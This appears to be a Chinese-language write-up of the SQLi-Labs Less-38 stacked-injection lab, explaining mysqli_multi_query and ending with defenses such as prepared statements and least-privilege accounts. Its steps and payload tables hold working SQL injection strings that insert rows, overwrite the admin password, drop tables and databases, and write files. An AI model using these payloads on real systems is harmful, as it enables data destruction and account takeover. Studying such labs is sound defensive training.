# SQLi-Labs Less-38 堆叠注入 通关笔记

> 前面所有关卡都是"一条语句"。
>
> **L38 用 `mysqli_multi_query`——可以用 `;` 执行多条语句。**
>
> 这意味着你能 **insert / update / delete**。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-38 (Stacked Query) |
| 地址 | `http://localhost/sqli-labs/Less-38/` |
| 参数 | GET `id` |
| 特点 | **支持堆叠查询** |
| 回显位 | ❌ 没有（页面空白） |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";

if (mysqli_multi_query($con1, $sql)) {
    // ...
} else {
    print_r(mysqli_error($con1));
}
```

### 2.1 关键函数

| 函数 | 能执行几条语句 |
| --- | --- |
| `mysqli_query` | **1 条** |
| `mysqli_multi_query` | **多条（用 `;` 分隔）** |

### 2.2 为什么页面空白

**`mysqli_multi_query` 只是"执行"，不取结果。**

**代码里没有 `mysqli_store_result()` / `mysqli_fetch_array()`，所以页面什么都不显示。**

**但这不影响"增删改"生效。**

---

## 三、我的解题步骤

### 步骤 1：先确认页面空白

```
?id=1
```

**页面：空白（没有 Your Login name）。**

**不代表失败——只是不显示结果。**

### 步骤 2：堆叠插入一条数据

```
?id=1'; insert into users(id,username,password) values(99,0x737461636b6564,0x737461636b6564) -- 
```

> `0x737461636b6564` 是 `stacked` 的十六进制

**页面：空白。**

**但数据库里真的多了一条：**

```
id=99, username=stacked, password=stacked
```

**我实测确认过——插入成功。**

### 步骤 3：验证

**用另一个接口查：**

```
http://localhost/sqli-labs/Less-1/?id=99
```

**能看到 `stacked`。**

**或者直接连数据库：**

```sql
select * from security.users where id=99;
```

### 步骤 4：清理

```sql
delete from security.users where id=99;
```

---

## 四、原理分析

### 4.1 堆叠注入能做什么

| 操作 | payload |
| --- | --- |
| 插入 | `; insert into users values(...)` |
| 修改 | `; update users set password='123' where username='admin'` |
| 删除 | `; delete from users where id=1` |
| 建表 | `; create table test(a int)` |
| 删库 | `; drop database security` |
| 写文件 | `; select ... into outfile '/path'` |

**这是 SQL 注入里"破坏力最大"的一种。**

### 4.2 为什么这里能执行多条

```sql
SELECT * FROM users WHERE id='1'; 
INSERT INTO users VALUES(99,'stacked','stacked'); -- '
```

**`mysqli_multi_query` 会把整串当"多条语句"逐条执行。**

**而 `mysqli_query` 遇到 `;` 会报错。**

### 4.3 条件

| 条件 | 说明 |
| --- | --- |
| 驱动支持 | `mysqli_multi_query` / PDO 的 `exec` 多语句 |
| 数据库允许 | MySQL 默认允许 |
| 参数可控 | 这关满足 |

**大多数现代框架用 `mysqli_query` 或 PDO 预处理 → 堆叠注入不成立。**

---

## 五、怎么看到结果

**堆叠注入通常"没有回显"，因为它只执行不取结果。**

**三种验证方式：**

| 方式 | 做法 |
| --- | --- |
| 用别人的查询接口 | 比如 `Less-1/?id=99` 查你插入的数据 |
| 直连数据库 | Navicat / mysql 客户端 |
| 写文件 | `into outfile` 写个可见的文件 |

---

## 六、危害演示（只说，不真做）

```sql
-- 加一个管理员
?id=1'; insert into users(username,password) values('hacker','123456') -- 

-- 改掉管理员密码
?id=1'; update users set password='hacked' where username='admin' -- 

-- 删掉表
?id=1'; drop table users -- 

-- 删掉库
?id=1'; drop database security -- 
```

**最后两条是"毁灭性"的——在真实环境里会造成业务停摆。**

**测试时千万别在真实系统上试。**

---

## 七、踩坑

### 坑 1：以为页面空白就是失败

**堆叠注入本来就不回显。**

**要去数据库里看。**

### 坑 2：用 `mysqli_query` 的关卡试堆叠

**会报错：**

```
You have an error in your SQL syntax ... near '; insert ...'
```

**只有 `multi_query` 才支持。**

### 坑 3：`;` 后面忘写空格

**`;insert` 有的写法会失败，写 `; insert` 更稳。**

### 坑 4：引号没闭合

**`-- ` 后面的空格别丢。**

---

## 八、防御

### 8.1 用 `mysqli_query` 而不是 `multi_query`

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**预编译天然不支持多语句。**

### 8.2 数据库账号最小权限

```sql
-- 只给 SELECT
GRANT SELECT ON app_db.* TO 'app'@'localhost';
```

**没有 INSERT/UPDATE/DELETE 权限，堆叠写入就无效。**

### 8.3 关闭多语句

**PDO：**

```php
$pdo = new PDO($dsn, $user, $pass, [
    PDO::ATTR_EMULATE_PREPARES => false,   // 关闭模拟预处理
]);
```

**模拟预处理时，PDO 可能允许多语句。**

---

## 九、总结

| 要点 | 内容 |
| --- | --- |
| 特点 | `mysqli_multi_query` 支持多语句 |
| 分隔 | `;` |
| 回显 | ❌ 没有 |
| 能力 | **增删改、建表、删库** |
| 验证 | 去数据库里看 |

**一句话**：

> **普通注入是"读"，堆叠注入是"写"。**
>
> **一字之差，从"偷看"变成"改数据"。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: mysqli_multi_query](https://www.php.net/manual/zh/mysqli.multi-query.php)
- [OWASP: SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
